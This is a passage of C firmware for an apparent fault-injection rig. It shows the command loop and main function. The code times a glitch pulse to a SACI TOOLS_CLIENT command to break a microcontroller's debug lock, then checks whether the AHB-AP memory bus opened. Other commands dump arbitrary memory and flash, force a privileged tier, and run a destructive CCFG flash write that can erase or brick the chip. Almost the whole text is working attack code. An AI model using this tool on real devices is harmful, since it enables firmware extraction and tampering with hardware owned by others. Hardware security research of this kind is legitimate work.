            if (dma_words > GLITCH_BUFFER_SIZE + 1) dma_words = GLITCH_BUFFER_SIZE + 1;
            prepare_dma();

            // 5+6) Send TOOLS_CLIENT and fire on the send anchor. Interrupts stay
            //      off from the send through the fire so the anchor->pulse latency
            //      is a fixed handful of instructions (no IRQ jitter). No RX poll.
            bool fired = false;
            int sr;
            {
                uint32_t isr = save_and_disable_interrupts();
                sr = saci_send_hdr_anchored(SACI_HDR_TOOLS_CLIENT);
                if (sr == SACI_OK) {
                    trig(true);
                    dma_channel_start(dma_chan);
                    fired = true;
                    dma_channel_wait_for_finish_blocking(dma_chan);
                    trig(false);
                }
                restore_interrupts(isr);
            }
            if (sr != SACI_OK) { printf("TX=FAIL(%d).", sr); break; }
            printf("FIRE=%d ", fired ? 1 : 0);

            // 7) Probe the AHB-AP: non-zero IDR => the memory bus came up.
            uint32_t idr = 0;
            int ir = ahb_read_idr(&idr);
            printf("IDR=%08lX(%d) ", (unsigned long)idr, ir);

            // 8) Confirm with an actual flash read at 0x0.
            uint32_t w0 = 0xFFFFFFFFu;
            int fr = ahb_read32(0x00000000u, &w0);
            bool open = (ir == SWD_OK && idr != 0 &&
                         fr == SWD_OK && w0 != 0 && w0 != 0xFFFFFFFFu);
            printf("FLASH0=%08lX(%d) OPEN=%d.", (unsigned long)w0, fr, open ? 1 : 0);
            break;
        }

        case 'A': { // AHB-AP probe. Brings up the DP and reads the AHB-AP IDR;
                    //   if alive (non-zero IDR), reads CPUID (0xE000ED00) and
                    //   VTOR (0xE000ED08). Non-zero IDR => the core memory bus
                    //   is open (debug unlocked, or a glitch opened it).
            printf("A ");
            int r = swd_dp_bringup();
            if (r != SWD_OK) { printf("DP=FAIL(%d).", r); break; }
            uint32_t idr = 0;
            r = ahb_read_idr(&idr);
            printf("IDR=%08lX(%d) ", (unsigned long)idr, r);
            if (r == SWD_OK && idr != 0) {
                uint32_t v = 0;
                if (ahb_read32(0xE000ED00u, &v) == SWD_OK)
                    printf("CPUID=%08lX ", (unsigned long)v);
                if (ahb_read32(0xE000ED08u, &v) == SWD_OK)
                    printf("VTOR=%08lX ", (unsigned long)v);
            }
            printf(".");
            break;
        }

        case 'B': { // Blank-map sweep: VERIFY_MAIN blank-check on all 256 main
                    //   sectors (read-only). Prints blank/!blank/denied/err
                    //   counts and the first blank sector. Mirrors Probe 5b.
            printf("B ");
            int r = swd_dp_bringup();
            if (r != SWD_OK) { printf("DP=FAIL(%d).", r); break; }
            r = saci_arm();
            if (r != SACI_OK) { printf("ARM=FAIL(%d).", r); break; }
            int nblank = 0, nnb = 0, ndenied = 0, nerr = 0, first_blank = -1;
            for (int i = 0; i < FLASH_SECTOR_COUNT; i++) {
                int vb = saci_verify_blank((uint32_t)i * FLASH_SECTOR_SIZE);
                if      (vb == 0x00) { if (first_blank < 0) first_blank = i; nblank++; }
                else if (vb == 0x89) nnb++;
                else if (vb == 0x86) ndenied++;
                else                 nerr++;
            }
            printf("blank=%d !blank=%d denied=%d err=%d first_blank=%d.",
                   nblank, nnb, ndenied, nerr, first_blank);
            break;
        }

        case 'G': { // TOOLS_CLIENT tier probe (0x17), then EXIT (0x07) if not
                    //   promoted. STATE-CHANGING: on success the chip is left in
                    //   TOOLS tier (clears at POR), after which AHB-AP ('A')
                    //   should read non-zero. Run last, like saci_probe.py.
            printf("G ");
            int r = swd_dp_bringup();
            if (r != SWD_OK) { printf("DP=FAIL(%d).", r); break; }
            r = saci_arm();
            if (r != SACI_OK) { printf("ARM=FAIL(%d).", r); break; }
            uint32_t hdr = 0; int wc = 0;
            r = saci_cmd(SACI_HDR_TOOLS_CLIENT, NULL, 0, &hdr, NULL, 0, &wc);
            if (r != SACI_OK) { printf("TOOLS=FAIL(%d).", r); break; }
            uint8_t res = saci_hdr_result(hdr);
            printf("TOOLS=%02X ", res);
            if (res == 0x00) {
                printf("(TOOLS tier; try 'A').");
            } else {
                r = saci_cmd(SACI_HDR_EXIT, NULL, 0, &hdr, NULL, 0, &wc);
                printf("EXIT=%02X(%d).", (r == SACI_OK) ? saci_hdr_result(hdr) : 0, r);
            }
            break;
        }

        case 'L': { // Read memory/flash via AHB-AP. args: addr(4B BE), n(1B words,
                    //   1..64). Assumes the DP is already up (run 'A'/'G'/'Z'
                    //   first; the DP stays live between commands).
                    //   Reply: L<st><faultidx:4hex><n:2hex><word:8hex>...  where
                    //   st = O (ok) | I (isolated: region firewalled, words from
                    //   faultidx on are 0) | E (SWD transport error).
            uint32_t addr = read_be32();
            uint8_t  n    = read_blocking_byte();
            if (n == 0)  n = 1;
            if (n > 64)  n = 64;
            uint32_t fbuf[64];
            int fault_idx = -1;
            int st = ahb_read_mem(addr, fbuf, n, &fault_idx);
            char sc = (st == AHB_OK) ? 'O' : (st == AHB_ISOLATED) ? 'I' : 'E';
            printf("L%c%04X%02X", sc, (unsigned)(fault_idx & 0xFFFF), (unsigned)n);
            if (st != AHB_SWDERR) {
                for (int i = 0; i < n; i++) printf("%08lX", (unsigned long)fbuf[i]);
            }
            printf(".");
            break;
        }

        case 'W': { // PROG_CCFG — DESTRUCTIVE flash write to CCFG @ 0x4E020000.
                    //   Args: 2048 bytes (512 words, LE) of a FULL, CRC-correct CCFG
                    //         image, streamed raw after the 'W' byte.
                    //   Precondition: SACI mailbox is live (TOOLS tier after a
                    //   successful glitch), DP is already up, and the target's
                    //   CURRENT CCFG permits flash programming
                    //   (allowFlashProgram = ALLOW). The host is expected to have
                    //   checked that before sending this command.
                    //   Reply: W<st><res:2hex>.
                    //     st = O ok (res = SACI result byte, 00 = SUCCESS)
                    //        | T transport failure (res = |SACI_ERR_* code|)
                    //   The chip won't revert to a prior CCFG — a wrong value for
                    //   the gate key tamper-erases the chip; a bad CRC bricks CCFG
                    //   (ROM falls back to blank-default).
            uint32_t ccfg_words[CCFG_WORDS];
            for (int i = 0; i < CCFG_WORDS; i++) {
                uint8_t b0 = read_blocking_byte();
                uint8_t b1 = read_blocking_byte();
                uint8_t b2 = read_blocking_byte();
                uint8_t b3 = read_blocking_byte();
                ccfg_words[i] = (uint32_t)b0
                              | ((uint32_t)b1 << 8)
                              | ((uint32_t)b2 << 16)
                              | ((uint32_t)b3 << 24);
            }
            int r = saci_prog_ccfg(ccfg_words);
            if (r < 0) printf("WT%02X.", (unsigned)(-r) & 0xFFu);
            else       printf("WO%02X.", (unsigned)r & 0xFFu);
            break;
        }

        case '\n': case '\r':
            break;
        default:
            printf("?%c.", c);
        }
        gpio_put(LED_PIN, 0);
    }
}

int main() {
    set_sys_clock_khz(250000, true);   // 4 ns/sample
    stdio_init_all();
    multicore_launch_core1(core1_entry);
    while (true) sleep_ms(1);
}
